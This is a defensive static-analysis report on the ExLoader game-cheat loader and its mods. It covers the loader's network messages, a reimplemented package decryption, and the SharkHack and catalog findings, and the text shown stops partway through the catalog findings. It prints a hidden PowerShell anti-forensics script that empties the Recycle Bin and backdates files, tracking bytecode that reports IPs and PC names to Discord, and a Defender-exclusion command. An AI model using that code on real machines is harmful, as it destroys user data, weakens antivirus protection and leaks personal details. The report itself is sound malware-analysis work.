[← Vacbin](../README.md)

# ExLoader: the loader and every mod it serves

Short answer: **no RAT, stealer or dropper, in the loader or in any of the 141 mods it served when I checked. The loader itself is high-risk riskware, and five mods do things to your PC you should know about.**

ExLoader is a Windows game-cheat loader from `com.swiftsoft`. I wanted to know whether it, or anything it hands out, is a trojan, a RAT, a stealer or a dropper. I worked entirely offline and never ran any of it. I read the loader, then downloaded and decrypted every Windows package in its catalog (321 packages plus 106 extra components) and went through each one.

**The loader** delivered exactly what it advertises, so it isn't a dropper in the usual sense. It is still high-risk riskware. It runs as administrator, can add Microsoft Defender exclusions, injects server-chosen code into games, can start kernel drivers, has an anti-forensics "Eraser", sends your Steam ID when you launch a mod, and lets the server steer a crash-report feature that uploads a local file. The dropper risk is about what it *could* deliver: the server decides what you get, and it runs as admin behind a Defender exclusion.

**SharkHack**, the free CS2 cheat I started with, is an ordinary internal cheat: no network code, no credential access, no persistence, no second payload ([details](#sharkhack-in-depth)).

**The rest of the catalog** behaves like the cheats it claims to be, with these exceptions:

| | Mod | What it does to you |
|---|---|---|
| 1 | **Celestial** (Minecraft 1.12.2) | Programmed to send your public IP, Windows user name and PC name to the developer's Discord when the client starts, and for every server you join. The webhooks have since been deleted, so the data currently goes nowhere. |
| 2 | **Extender** (CS:GO legacy) | Installs a signed driver with a known vulnerability (CVE-2020-12446) and an unsigned kernel driver. Both give programs raw access to physical memory. |
| 3 | **Night DLC / Nightix** (Minecraft) | Has a "self-destruct" module that runs hidden PowerShell. It edits the Everything search tool's settings, deletes Recent-file shortcuts and **empties your whole Recycle Bin**. |
| 4 | **MayrrX64** (Garry's Mod) | Reads the Steam login (refresh) tokens saved on your PC for its account switcher. After you quit, it runs a hidden PowerShell cleaner that backdates file timestamps. |
| 5 | **HPP v4** (CS 1.6) | Programmed to send a serial number derived from your hardware to its vendor's licence server. |

One more is worth knowing about: **BaffClient** (Rust) shipped with an IP-and-username logger, and in the build ExLoader serves, someone has patched that logger out with 8 KB of NOPs. Four files I couldn't see into: both **XONE** launchers (CS2) and **NAIM** are packed with commercial protectors, and Celestial's 1.16.5 build runs on a 65 MB protected native library. I'm calling those *undetermined*, not clean.

A second pass covered what the first left out. I followed the Roblox loaders to the 206 scripts they fetch, decoded the strings of five obfuscated Minecraft clients, and checked all 12 Android packages. The readable scripts, the decoded clients and the APKs turned up nothing malicious. Most of the Roblox payloads are obfuscated, including every one for the pet and item games, and those stay undetermined ([details](#9-second-pass-remote-scripts-obfuscated-clients-android-packages)).

My verdicts cover loader build 4.0.69+3386 and the packages its catalog served on 26 December 2026. Everything below is static analysis. Domains are defanged. I left out embedded secrets (a Google Analytics API secret and Discord webhook tokens) and the personal name on one code-signing certificate.

---

## Contents

1. [What was analysed](#what-was-analysed)
2. [How I worked](#how-i-worked)
3. The loader
   - [The installer](#the-installer)
   - [The loader application](#the-loader-application)
   - [What it sends over the network](#what-it-sends-over-the-network)
   - [The crash-file upload](#the-crash-file-upload)
   - [Getting the packages without logging in](#getting-the-packages-without-logging-in)
   - [Decrypting the packages](#decrypting-the-packages)
4. [SharkHack in depth](#sharkhack-in-depth)
5. The rest of the catalog
   - [How the catalog was fetched and triaged](#how-the-catalog-was-fetched-and-triaged)
   - [Findings across the catalog](#findings-across-the-catalog)
   - [Second pass: remote scripts, obfuscated clients, Android packages](#9-second-pass-remote-scripts-obfuscated-clients-android-packages)
   - [Things that looked bad but weren't](#things-that-looked-bad-but-werent)
   - [Checks against official releases](#checks-against-official-releases)
6. [Antivirus, sandbox and hash results](#antivirus-sandbox-and-hash-results)
7. [Limits](#limits)
8. [If you already ran it](#if-you-already-ran-it)
9. [Appendix: every mod](#appendix-every-mod)

---

## What was analysed

The loader and SharkHack:

| Artifact | Size | SHA-256 |
|---|---:|---|
| `ExLoader_Installer.exe` (outer WinRAR SFX) | 16,568,786 | `12c7580252330762c32629d3263e6987c8310d3ed43472e589bc1ce11efa5050` |
| Inner installer runner | 90,112 | `941ef041236b69d717e241e4d5759972995c93428410f03ad7617a2594ae9272` |
| Installer `data/app.so` | | `b5a65100cd0f0061d046d91ab549c297219e0cda7e571f65d8add6e0cf5409c0` |
| `ExLoader.zip` (app 4.0.69+3386) | 21,424,948 | `f1b7ed4033a74627b1ea9c1c8af99d1bbf9b7c523480879546a4b2bcfee4f235` |
| `ExLoader.exe` | 206,336 | `789d6232bf3ed9485b50f3282c75390f78bedac681a75579d21f3ce17fb11905` |
| App `data/app.so` | 18,695,048 | `fe96da16746d5ef2152645d35c6616c4ad24d98c261d9a46bf42a163e4125ff4` |
| Public catalog `offline/modifications.dat` | 693,440 | `994bf5990ffca48aa401f6bb66f4e7b7ef90d57d5c5b80f16c9659ef0ca0ac05` |
| SharkHack package `modifications/241_1790244024.dat` | 1,361,728 | `fad4650a3c86155b64d33acda40a386f5877f0ec9148bfc034587cb07e688a5c` |
| SharkHack DLL (decrypted) | 4,985,856 | `0f6bc358a2856dc64239630bf4a52e5bed0ad6024b526c4e916ab2c09603996f` |

None of the loader's executables carry an Authenticode signature.

The catalog lists 141 mods, 348 package files across all their versions:

| | Count | Notes |
|---|---:|---|
| Mods in the catalog | 141 | CS2, CS:GO legacy, CS:S, CS 1.6, Rust legacy, TF2, L4D2, Dota 2, GTA V, Garry's Mod, Among Us, Phasmophobia, Lethal Company, Roblox, Minecraft and others |
| Package files listed | 348 | One per mod version |
| Found on the content host | 335 | DoomsDay's 12 versions and Enigma V3's Dota 2 build return 404. Two requests that timed out the first time succeeded on retry |
| Android APKs | 12 | Geometry Dash repacks, Null's Brawl/Clash, Standoff 2 fan games, Toca Boca. 8.9 GB, checked in the [second pass](#android-packages) |
| **Windows packages downloaded and decrypted** | **322** | Unique files (two catalog entries share one), 1.2 GB, fetched 26 December 2026 |
| Extra components (archives, drivers, runtimes) | 106 | 612 MB from ExLoader's host, plus 65 files mirrored from other projects |

The 321 packages unpacked to 96 Windows executables or DLLs, 150 JAR/ZIP archives, 70 text files (mostly Roblox loaders and launch paths), 4 Windows shortcuts and 1 JSON data file. Inside those were 211 PE files and several thousand Java classes.

Unless I say otherwise, a hex address in the loader sections is a **file offset inside the uncompressed 4.0.69+3386 `data/app.so`**. Addresses in DLLs are virtual addresses at the DLL's image base (usually `0x180000000`); offsets in other files are labelled as file offsets.

## How I worked

The ground rules:

- Nothing was executed: not the installer, not `ExLoader.exe`, not any module. I didn't log in and I didn't launch a mod.
- I kept samples outside the working tree. Anything saved from a sample or a server got an `.inert` suffix and a Windows `Zone.Identifier` stream (`ZoneId=3`), and was written with exclusive create so existing evidence couldn't be overwritten.
- The only requests I made to ExLoader infrastructure were anonymous GETs for public files: the app ZIP, the catalog, and the mod packages and components.
- Hash lookups sent hashes only. No sample went to a scanner. The one request to anything a sample points at was a read-only status check on Celestial's three Discord webhooks.

### Tools

- **REA** for PE metadata: imports, exports, certificates, resources and entropy. Its Ghidra provider wasn't configured on this machine, so I ran Ghidra myself.
- **Ghidra 12.2 headless** for the native wrappers and the SharkHack DLL, with a few small scripts (below).
- **Capstone 5** from Python for targeted disassembly and byte scans.
- A set of **Python helpers for Dart AOT snapshots**. ExLoader is a Flutter app, so nearly all of its logic is compiled Dart inside `app.so`, with no symbols in the usual sense.
- **`javap`** for Java bytecode, and offline reimplementations of each custom string cipher I needed to read.

### Reading a Flutter AOT snapshot

Flutter release builds compile Dart to native x64 code. A string literal becomes an entry in the object pool, and code reaches the pool through the `r15` register. So the approach was:

1. Parse the snapshot's serialized string table.
2. Map each object-pool index to the object it holds.
3. Walk the instruction table to find function boundaries and owners.
4. Scan for `[r15 + disp]` loads to find which function uses which string or constant.

Here is the Capstone side of step 4, simplified:

```python
import capstone as cs

md = cs.Cs(cs.CS_ARCH_X86, cs.CS_MODE_64)
md.detail = True

def pool_refs(code: bytes, start: int):
    """Yield (address, pool_index) for every load from the Dart object pool (r15)."""
    for ins in md.disasm(code, start):
        for op in ins.operands:
            if op.type == cs.x86.X86_OP_MEM and op.mem.base == cs.x86.X86_REG_R15:
                # r15 is a tagged pointer (+1); entries start 16 bytes in, 8 bytes each
                yield ins.address, (op.mem.disp - 15) // 8
```

With pool indices resolved to strings, a function that loads `"Add-MpPreference"` or `"https://data.exloader[.]net/modifications/"` stands out right away. From there I followed calls through the dispatch table to the packet encoders and the common `Network.send`.

Two Dart details matter when reading this code:

- **Booleans.** True and false are two heap objects that differ in bit `0x10` of their address, so a branch on a bool looks like `test al, 0x10`.
- **Constants on the thread object.** The thread object in `r14` holds `null` at `[r14+0x80]`, `true` at `[r14+0x90]` and `false` at `[r14+0x98]`.

---

## The installer

The download is a WinRAR ZIP self-extractor. It is `asInvoker` itself, unpacks silently to `%LOCALAPPDATA%\com.swiftsoft\unpack` and starts an inner `ExLoader_Installer.exe`, which requests `requireAdministrator` (manifest at offset `0x15a91`). The inner runner hosts a Flutter engine. That Flutter app downloads `hxxps://data.exloader[.]net/ExLoader.zip`, offers third-party software (separate branches for Avast, Opera and Yandex), and creates `ExLoader.lnk` through PowerShell and WScript.Shell.

The installer's Flutter code already contains the Defender exclusion builder (`Add-MpPreference -ExclusionPath` at `0x6892bf` in the installer's `app.so`). It also queries SecurityCenter2 for installed antivirus, reads the installed-programs list, reads Windows registration fields and the GPU, and does a region lookup that feeds the offer logic.

## The loader application

`ExLoader.exe` is a small native runner (`requireAdministrator`, manifest at `0x32071`) for a much bigger Flutter app plus four native plug-ins. These are the capabilities that matter:

| Capability | Where | Notes |
|---|---|---|
| Injects game modules | launch code around `0xc35a14`, `0xc37b53` | Process memory writes, remote threads, a separate Steam module, and a file-replacement mode. Expected for a cheat loader. |
| Kernel drivers | two launch paths | Calls a helper that creates and starts a driver service. Reads, but doesn't change, the HVCI and vulnerable-driver-blocklist settings. The ZIP contains no `.sys` file; a driver comes with a module ([Extender's do](#2-extender-ships-two-kernel-drivers)). |
| Defender exclusions | several download and launch paths | Builds `Add-MpPreference -ExclusionPath <path>` after checking a trust preference. The path is decided at runtime. |
| Anti-forensics ("Eraser") | settings and cleanup | Targets ExLoader traces in the Application event log, Prefetch, registry execution history and SRUM. |
| Name randomisation | settings | Can randomise the executable name, folder and window title. |
| Bundled offers | offer logic | Partner IDs, regional rules and installer command lines. |

I found **no** browser credential theft, wallet theft, global keylogger, remote shell, or Run-key and scheduled-task persistence in the loader. It does import a key-state API and use the clipboard, but those come from the UI framework.

## What it sends over the network

The loader talks to `api.exloader[.]net` or `proxy`, `proxy1`, `proxy2` or `proxy3` under the same domain, on raw **TCP 51182**. The port is the untagged integer `0xc7ee` passed at `0x97bbad`. Content comes over HTTPS from `data.exloader[.]net`, with fallbacks to `data2`, `data3`, `exloader[.]app` and `rdce[.]me`.

Every packet uses the same 16-byte header, written in `Network.send` (`0x86cdf8`):

```text
offset  size  field
0x00    2     message id
0x02    2     constant 1
0x04    8     client timestamp (ms)
0x0c    4     length of the transformed body
0x10    ...   body (encrypted; short bodies get random padding on retries)
```

I traced every send site to its encoder. In order of appearance:

| Phase | Message | Body (before encryption) |
|---|---|---|
| Startup | 10100 ClientHello | null string and a retry flag (5 bytes) |
| Startup | 10127 ClientCryptoInit | the byte `0x7f` |
| Guest login | 10164 LoginGuest | device-derived identifier and a bool ("has logged in before") |
| Home screen | 10165, 10174, 10170, 10116, 10128 | one zero byte each (banners, reputation, filters, themes, games) |
| Home screen | 10113, 10103 | the literal list `["Platform.All"]` |
| Home screen | 10105 ModificationsRequest | the mod IDs whose cached details are stale |
| Mod download | 10106 ModificationDataRequest | game ID, mod ID, optional version |
| **Mod launch** | **10109 ModificationRun** | **game ID, mod ID, Steam64 ID**, a zero byte |
| Crash | 10117 ModificationCrashReport | game, mod and folder IDs, launch flag, **compressed file bytes** |
| Errors | 10119 ClientException | compressed diagnostic text |

A few things stand out:

- **The device identifier** comes from MachineGuid, deviceId, username, domain and logon values, and is transformed before storage (initialiser at `0x11bcb20`). It links guest sessions to one PC. I couldn't confirm that the raw MachineGuid is sent.
- **The Steam ID.** On a successful launch, `_sendLaunchData` (`0xc62fb9`) reads `ActiveUser` from `HKCU\Software\Valve\Steam\ActiveProcess`, turns it into a Steam64 ID and sends it together with the game and mod IDs, even for guests. That tells ExLoader which Steam account ran which cheat.
- **Error reports** can go out before login (`readyToSend(ignoreAuth: true)` at `0x9ede0d`). They include a "Device info" map: computer and user name, CPU cores, RAM, Windows version and build, install date, product ID and registered owner.
- **Google Analytics.** A login event goes to `www.google-analytics[.]com/mp/collect` (measurement ID `G-JNKM0Y3V3P`) with language, resolution, geo ID, versions and guest status.

## The crash-file upload

This is the most worrying design choice in the loader. Each mod's catalog record can carry crash-folder rules, consisting of a folder type, folder name, file extension and priority. The record decoder reads them at `0xb3f96c`, and the server supplies them. When a crash report fires, the loader:

1. resolves the folder through a shared path resolver that knows both game folders and **user-profile** folders (`0xc2f5bc`);
2. picks recent files with the configured suffix (`0xc2fea4`), `.mdmp` by default but configurable, without checking that the file really is a minidump;
3. compresses the file and sends it in message 10117, with no redaction and no per-file prompt.

I found no check that the resolved folder stays inside the game directory. In principle, then, the server could point the feature at another folder and a different extension.

To see what the server actually asks for, I pulled the public catalog and parsed all 141 records. Only five define crash folders, and all five use folder `game`, extension `.mdmp`, and a reporting window that has already closed:

| Mod | ID | Reporting cutoff (UTC) |
|---|---:|---|
| Evolve.xyz | 298 | 2026-03-11 16:45 |
| Fatality.win | 36 | 2026-05-29 16:06 |
| Enigma V3 | 177 | 2026-11-26 22:42 |
| ExHack | 236 | 2026-11-23 18:39 |
| SharkHack | 241 | 2026-09-25 09:44 |

So the catalog doesn't currently abuse this. The capability is there all the same.

## Getting the packages without logging in

I wanted the actual payloads, ideally without authenticating to ExLoader. The client has an offline fallback, so I traced whether it gets there without logging in. It does. Here is the branch in `connectionErrorCallback` (`0x86e41c`), reconstructed from the disassembly. The Dart below is my reconstruction from the call targets, not decompiler output.

```dart
// after switchDomain() has cycled through api + proxy1..3 and all failed (0x86e928)
await verifyUpdatesWithFallback();                                   // 0x86e9af
await downloadCacheFromHttps(".../offline/modifications.dat");       // 0x86ea2a
await downloadCacheFromHttps(".../offline/games.dat");               // 0x86ea6b
if (isCacheAvailable(Modifications) && isCacheAvailable(Games)) {    // 0x86ea85, 0x86eaac
  refreshAvailability();                                             // 0x86eada
  if (prefs.get(kUserToken) == null) {
    prefs.safeSet(kUserToken, "Guest");                              // 0x86eb8b
  }
  router.go("/welcome_back");                                        // 0x86ebf6
  initPostAuthSequence();                                            // 0x86ec06
}
// no LoginGuest (10164) or LoginToken (10102) is sent on this branch
```

Then `installDatFile` (`0xb63300`) asks `readyToSend()` (`0x801890`). That returns false unless the socket is in one specific state, so the code skips the API transfer and downloads over HTTPS:

```text
hxxps://data.exloader[.]net/modifications/ + <record file name>      (0xb65b00)
downloadFile(...)                                                     (0xb65d41)
```

The request carries no token or session field. A plain GET for `modifications/241_1790244024.dat` returned HTTP 200.

## Decrypting the packages

The completion callback (`0xb72168`) passes the file to `_isolatedDecrypt` (`0xb74f90`, with the isolate body at `0xb7504c`). Reading that function and the cipher it uses gives this layout:

```text
package   = nonce[12] || ciphertext
cipher    = DartChacha20 (built once by the DownloadsCipher initialiser, 0x85f208)
            IETF ChaCha20, block counter 0
"MAC"     = compared against a constant (0x85bd9c), so it authenticates nothing
key       = SHA-256( UTF-8( str(N) ) )                 (_deriveKey, 0x85b08c)
N         = an integer from the mod record (0xb722b7), or 0 (per a flag at 0xb7227a)
after     = XZ, GZip or Zstandard, detected by magic (0xb753f2 onward)
```

For SharkHack, N is the mod ID, **241**. The key is the SHA-256 of a three-character string that's printed in the public catalog. In practice the encryption is obfuscation.

I reimplemented it with only the Python standard library. The ChaCha20 core is the textbook RFC 8439 block function, checked against the RFC's test vectors (§2.3.2 and §2.4.2). The part specific to ExLoader is short:

```python
import hashlib, lzma

def derive_key(n) -> bytes:
    return hashlib.sha256(str(n).encode("utf-8")).digest()

blob   = open("sharkhack-fad4650a3c86.inert", "rb").read()
nonce  = blob[:12]                       # 5a7ba0d5ac4058ea23c46fc7
plain  = chacha20(derive_key(241), nonce, blob[12:], counter=0)
assert plain[:6] == b"\xfd7zXZ\x00"      # XZ magic: right key on the first try
image  = lzma.decompress(plain)
assert image[:2] == b"MZ" and len(image) == 4_985_856   # matches the catalog's fileSize
```

A wrong key value fails the XZ magic check, and the tests cover that too. I wrote the output as `module-0f6bc358a2856dc6.dll.inert` with an Internet-zone marker. It is never loaded.

The same scheme covers the whole catalog. All 321 Windows packages decrypted with `N` = their own mod ID; none needed a server-side secret ([how the rest were fetched and triaged](#how-the-catalog-was-fetched-and-triaged)).

---

## SharkHack in depth

SharkHack (mod 241) was the first module I decrypted, so it got the full treatment: every import call site and every encrypted string.

### Identity

- PE32+ x64 DLL with no exports. ExLoader's `hidden` launch method maps it manually.
- PDB path `D:\src\shark\shark-hack\x64\Release\SharkHack.pdb`.
- Entropy 6.05; not packed. No embedded second PE and no direct-syscall stubs.
- Statically linked libraries: Dear ImGui (DX11), FreeType, libpng, Brotli and bzip2 (for WOFF2 fonts), and nlohmann::json 3.11.2.

### Imports

The full import list is short:

```text
KERNEL32  USER32  ADVAPI32 (RegCreateKeyExA, RegSetValueExA, RegQueryValueExA, RegOpenKeyExA)
SHELL32 (ShellExecuteA)  D3DCOMPILER_47  IMM32
```

It imports nothing from `WS2_32`, `WININET`, `WINHTTP`, `URLMON`, `DNSAPI`, `CRYPT32` or `BCRYPT`, and has no delay-load table. A cheat that wanted to phone home would need sockets or HTTP from somewhere, so I also checked everything it resolves at runtime (below).

### Every sensitive call

Ghidra's import cross-references missed most `call [rip+IAT]` sites, so I scanned `.text` for RIP-relative references to each IAT slot and decompiled the functions that contain them.

```python
# find every instruction that references an IAT slot via RIP-relative addressing
for p in range(len(text) - 4):
    disp = int.from_bytes(text[p:p+4], "little", signed=True)
    target = TEXT_RVA + p + 4 + disp          # RIP = end of the 4-byte displacement
    if target in iat_slots:                    # {rva: "ShellExecuteA", ...}
        hits[iat_slots[target]].append(IMAGE_BASE + TEXT_RVA + p)
```

| API | Function | What it's for |
|---|---|---|
| `RegCreateKeyExA` / `RegSetValueExA` / `RegQueryValueExA` | `0x18011a2b0`, `0x18011a100` | `HKCU\SOFTWARE\SharkHack`: `Radar Pos X/Y` and `Spectators Pos X/Y`, where you left the overlay windows. No Run key. |
| `ShellExecuteA(NULL, "open", url, …)` | `0x1800f14c0` | A menu button that opens an affiliate ad: `hxxps://xone[.]fun/products/7-cs2-x1-internal?day=30&promo=sharkhack_ex` |
| `GetProcAddress(ntdll, …)` | `0x180180c10` | `NtReadVirtualMemory`, `NtQueryInformationProcess`, `NtOpenFile`. It signature-scans `client` and `cs2` and builds `ModuleIntegrityData_t` records, which spoofs CS2's module-integrity check. |
| `GetProcAddress` | `0x18011b910`, `0x18018ea20` | `tier0.dll` (`CUtlBuffer`, `LoadKV3FromKV3OrKV1`) and `CreateInterface` in the game's own modules |
| `LoadLibraryA` | `0x180139110` | XInput, for ImGui gamepad support |
| Toolhelp snapshot, `SuspendThread`, `Get/SetThreadContext` | `0x1801404b0` | The usual hooking-library pattern: freeze threads while patching game functions |
| `CreateFileA` + `MapViewOfFile` | `0x180216a20` | FreeType opening `C:\Windows\Fonts\tahoma.ttf`, read-only |
| `Get/SetClipboardData` | `0x18015b400` | Copy and paste in ImGui text fields |
| `FindFirstFileExW`, `DeleteFileW` | CRT | Listing and deleting your own configs in `C:\SharkHack\*.cfg` |
| `MessageBoxA` | `0x180180820` | `"Error: 0x…"` when initialisation fails |

Here is the registry writer in Ghidra, with the folded string literals decoded in comments:

```c
local_138 = 0x6f50207261646152; /* "Radar Po" */
uStack_130 = 0x582073;          /* "s X"      */
FUN_18011a2b0(..., &local_138, local_188);   // RegSetValueExA under HKCU\SOFTWARE\SharkHack
```

The only Steam access is drawing friend avatars. SharkHack gets `ISteamFriends` and `ISteamUtils` through `steamclient64`'s `CreateInterface`. The single use site (`0x180132750`) calls `ISteamFriends` vtable slot 34 (`GetSmallFriendAvatar`) for an avatar handle, then `ISteamUtils::GetImageRGBA` with a 0x1000-byte buffer, which is one 32×32 RGBA image. It doesn't touch session files (`ssfn*`, `config.vdf`, `loginusers.vdf`).

### The hidden strings

A plain `strings` pass on the DLL finds the ImGui and FreeType text and very little else, because SharkHack encrypts its literals at compile time. Each string is XORed with a 64-bit key that appears as an immediate at every decryption site:

```text
key (little-endian immediate): 0x5540a3612951d7bd
occurrences in .text:          270
functions containing them:     111
```

The useful trick is that Ghidra's decompiler constant-folds the XOR. A decompiled function shows the plaintext as integer literals, like `0x6f50207261646152` = `"Radar Po"` above. So instead of writing a decryptor, I:

1. found all 270 key immediates with a byte search;
2. decompiled just the 111 functions that contain them, with a small headless script (`DecompileAt.java`; decompiling the whole 5 MB DLL hit the per-function timeout too often to finish);
3. turned every hex literal in the output back into ASCII and stitched adjacent pieces together.

```python
for m in re.finditer(r"0x([0-9a-f]{4,16})\b", line):
    raw = int(m.group(1), 16).to_bytes((len(m.group(1)) + 1) // 2, "little")
    s = raw.split(b"\0")[0]
    if len(s) >= 2 and all(32 <= c < 127 for c in s):
        run += s                                  # keep joining 8-byte chunks
```

This is what came out:

- **CS2 schema names** used to find offsets: `C_CSPlayerPawn`, `CCSPlayerController`, `m_iHealth`, `m_pAimPunchServices`, `CCSWeaponBaseVData`, bone names such as `pelvis` and `spine_0`.
- **Game modules** it hooks or reads: `client`, `engine2`, `schemasystem`, `inputsystem`, `panorama`, `matchmaking`, `localize`, `materialsystem2`, `soundsystem`, `scenesystem`, `steamclient64`, plus byte signatures for each.
- **Panorama JavaScript** it injects into the CS2 main menu: `$.DispatchEvent('MatchAssistedAccept')` (auto-accept), `LobbyAPI.StopMatchmaking()`, `GameTypesAPI.DisableNewUserExperience()`, and a list of matchmaking error IDs.
- **Features**: glow and ESP, radar, spectator list, hit and damage events, grenade and C4 helpers, skin textures, sky colour, material and wall lists, `sv_autobunnyhopping`, sensitivity, and the "teammates are enemies" damage cvars.
- **Chat spam** advertising itself ("SharkHack is the best FREE cheat", "Download SharkHack cheat right now!").
- **Paths**: `C:\SharkHack\` with `.cfg`, `C:\Windows\Fonts\tahoma.ttf`, and `HKCU\SOFTWARE\SharkHack`.

Here is what's **not** in there: no URL besides the ad and FontAwesome's licence, no IP address, no hostname, and nothing referring to browser profiles (`Login Data`, `Local State`, cookies), Discord `leveldb`, wallets, `%APPDATA%`, Startup folders, `schtasks`, `cmd`, `powershell` or `rundll32`.

### Verdict on SharkHack

SharkHack is what it says on the tin. Its resource archive (`zip/SharkHack.tar.xz`, which only answers ExLoader's own user agent) holds nothing but empty folders and configs. It reads and draws game state, patches CS2 to dodge its integrity check, injects a few menu scripts, saves overlay positions and configs, and shows an ad. Using it breaks CS2's terms and could get your account banned. I found no sign that it steals data, spies on you or downloads anything.

---

## How the catalog was fetched and triaged

**Download names.** The loader builds each package URL from the catalog (`getModificationsDataFilePath` at `0xb714f8` in the 4.0.69+3386 `app.so`):

```
hxxps://data.exloader[.]net/modifications/<modId>_<revision>.dat
hxxps://data.exloader[.]net/modifications/<modId>_<revision>_<versionName>.dat   # per-version builds
```

`<versionName>` is the first `;`-separated part of the version label with every character outside `[a-zA-Z0-9._]` replaced by `_`, e.g. `177_1796160216_Counter_Strike_2.dat`. Component archives under `/zip/` and `/tools/` return 404 to a browser and 200 to the user agent `Dart/3.9 (dart:io)`, so I used that.

**Decryption.** Every package uses [the scheme above](#decrypting-the-packages), keyed with its own mod ID.

**Triage.** A script walked every archive recursively and parsed every PE (imports, exports, sections, entropy, signatures, overlays, embedded PEs, PDB paths) and every Java class constant pool. It flagged network APIs, URLs, browser, Discord, Steam and wallet paths, persistence, shell use, Defender tampering and mining strings. Then I looked at each hit by hand. Most hits were noise ([see below](#things-that-looked-bad-but-werent)). The real ones are the findings.

For the hits that mattered I went to the code: Capstone disassembly, Ghidra 12.2 headless decompilation of the relevant functions, and `javap` bytecode for the Java clients. For encrypted strings I reimplemented the decryptor offline (Nightix) rather than run anything.

## Findings across the catalog

### 1. Celestial 1.12.2 reports you to Discord

**Verdict: riskware (undisclosed tracking code; its webhooks are now deleted).** It doesn't steal passwords or tokens, but it was built to report who and where you are to the developer without asking.

| Artifact | SHA-256 |
|---|---|
| Component `zip/Celestial_1.12.2_light.tar.xz` | `2bf8a689a26545bab82eaca53f2859655dabe16ae7e8646551e401837a766036` |
| `minecraft.jar` inside it | `8ce572b519ae547e39b85ded7330cb1e77974fc90f8764644e718c1503df8472` |

ExLoader installs this to `%APPDATA%\Calestial_1.12.2` and starts it with its own Java (`{javaExe}` is the whole launch package). Three classes in the obfuscated jar contain hard-coded `discord[.]com/api/webhooks/…` URLs:

- **`a/UU`**, the client's core class, builds an embed titled **"Celestial Audit" / "User started client!"** in method `aBL()`:

  ```
  ldc "Celestial Audit"
  ldc "User started client!"
  ldc "Data:"           getstatic dPr, dPq        // cheat-account name and UID
  ldc "IP:"             invokestatic a/aaA.sA()    // public IP
  ldc "Computer name:"  System.getProperty("user.name") + System.getenv("COMPUTERNAME")
  ldc "Time:"           a/aaA.ig("Europe/Moscow")
  invokevirtual a/UV.execute()                      // POST to the webhook
  ```

- **`a/aaA`** gets the public IP from `hxxps://checkip.amazonaws[.]com` and formats the time.
- **`a/jS`**, the server-connect screen, sends **"Celestial Server Audit"** with the account, the server address and the time whenever you join a server. It also special-cases `play.reallyworld[.]ru`.

So the code hands the developer your IP, Windows account name, PC name and server history whenever the client runs.

**Update: the webhooks are gone.** A read-only request to each of the three returned `404 Unknown Webhook` (Discord code 10015) on 26 December 2026. Their IDs date them to November 2022, December 2022 and May 2023, so this is an old build that ExLoader still serves. Today the client still collects the data and tries to send it, but it reaches no one. That can change only if a new build ships with new webhooks.

Celestial's 1.16.5 build is different: its logic lives in a 65 MB protected native library ([#7](#7-what-i-couldnt-see-into)).

### 2. Extender ships two kernel drivers

**Verdict: riskware (high).** Nothing here attacks the user directly, but it puts a hole in Windows' kernel defences.

Extender (mod 2, CS:GO legacy) pulls two components besides its DLL:

| File | SHA-256 | Notes |
|---|---|---|
| `EneIo64.sys` (from `zip/EneIo64.tar.xz`, `7f70c04f…d5c9`) | `38c18db050b0b2b07f657c03db1c9595febae0319c746c3eede677e21cd238b0` | Signed 2014 hardware-utility driver. On [LOLDrivers](https://www.loldrivers.io/drivers/90ecbbf7-b02f-424d-8b7d-56cc9e3b5873/) as vulnerable: **CVE-2020-12446**, arbitrary physical-memory read/write from user mode. Installed to `%USERPROFILE%\AppData\Local\msi\drivers`, a folder named to look like MSI software. |
| `kernel_arch-amd64.sys` (from `zip/Kernel2Arch.tar.xz`, `c7064cf8…1819`) | `a7091718ce345743d11733d0784a6beb477ed6812ed978baaec8e36467bcdc9d` | **Unsigned**, built December 2026. Creates a device named after an unrelated company (`\Device\NetEaseInc64`) and exposes physical-memory access to user mode with weak access control. |
| `kernel_arch-arm64.sys` | `093ebdf8f0e85c948b801f32149290a1da5defcc502c71ac2d932ea2e600f5c2` | ARM64 build of the same driver. |

An unsigned driver can't load normally, and it's built the way manually mapped drivers are. The usual way to load one is through a vulnerable signed driver like `EneIo64.sys`. ExLoader also has a generic `sc create … type=kernel` path (`startDriver` at `0xd95cc0`; see [the loader application](#the-loader-application)). Either way, while these drivers are loaded, any program on the PC can read and write kernel memory. That's how malware disables security software, so a cheat that installs them leaves the door open for everything else. I'm deliberately not describing the drivers' interfaces in more detail.

### 3. Night DLC / Nightix self-destruct empties your Recycle Bin

**Verdict: riskware (anti-forensics, destroys user data when used).**

| Artifact | SHA-256 |
|---|---|
| Component `zip/Nightix_mods.tar.xz` | `f28c73c934c89918b90872d079908ceea2157288ce3d841db40d73e38ed4f2d2` |
| `client.jar` | `1c6ae9a17f9cedd593edc3fc1dede2d6e26237288f45b908b29271273cb776d4` |
| `StringPool.dll` (inside the jar) | `dd524325e5aa791b507d4593a1ba2ba6b1c989a44687ec512b3c43f4fc0eda11` |

The client hides its strings. Each class keeps encrypted byte arrays and calls `regullarTech.StringPool.c()`, which extracts `StringPool.dll` to `%TEMP%`, loads it and calls the native `meow()`. I disassembled the DLL's only export (`Java_regullarTech_StringPool_meow`, decryptor at `0x180002110`). It computes SHA-256 of the 4-byte big-endian ciphertext length (the SHA-256 initial constants are inlined), then runs ChaCha20 (constants `expand 32-byte k` are inlined) with that digest as the key and its first 12 bytes as the nonce:

```python
def nightix_string(ct: bytes) -> str:
    d = hashlib.sha256(len(ct).to_bytes(4, "big")).digest()
    return chacha20(key=d, nonce=d[:12], counter=0, data=ct).decode()
```

With that I decrypted all **2,109** protected strings in the 178 classes that use it. Only one module does anything outside the game. Module class `ru/client/ix` writes a script named `sys_cleaner_v2.ps1` to `%TEMP%` and runs it with:

```
powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File "<temp>\sys_cleaner_v2.ps1"
```

The decrypted script, trimmed:

```powershell
$everythingIni = "$env:APPDATA\Everything\Everything.ini"
# appends *FunTime*;*Litka*;*Execution*;*baritone*;*bariton* to exclude_folders / exclude_files,
# then restarts Everything hidden so those folders vanish from its search index
Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\*FunTime*" -Force   # same for *Litka*, *Execution*, *bariton*
$rbPath = "$env:SystemDrive\`$Recycle.Bin"
Clear-RecycleBin -Force -ErrorAction SilentlyContinue
$targetTime = (Get-Date).AddHours(-1)
# sets LastWriteTime/LastAccessTime of every $Recycle.Bin SID folder to an hour ago
```

It also rewrites Minecraft's `logs/latest.log` ("Logs sanitized."). This is meant to defeat the "screen-share checks" moderators on Russian Minecraft servers run with tools like Everything. It only runs when you turn the module on. But `Clear-RecycleBin -Force` deletes **everything** in your Recycle Bin, not just cheat files, and it doesn't ask first.

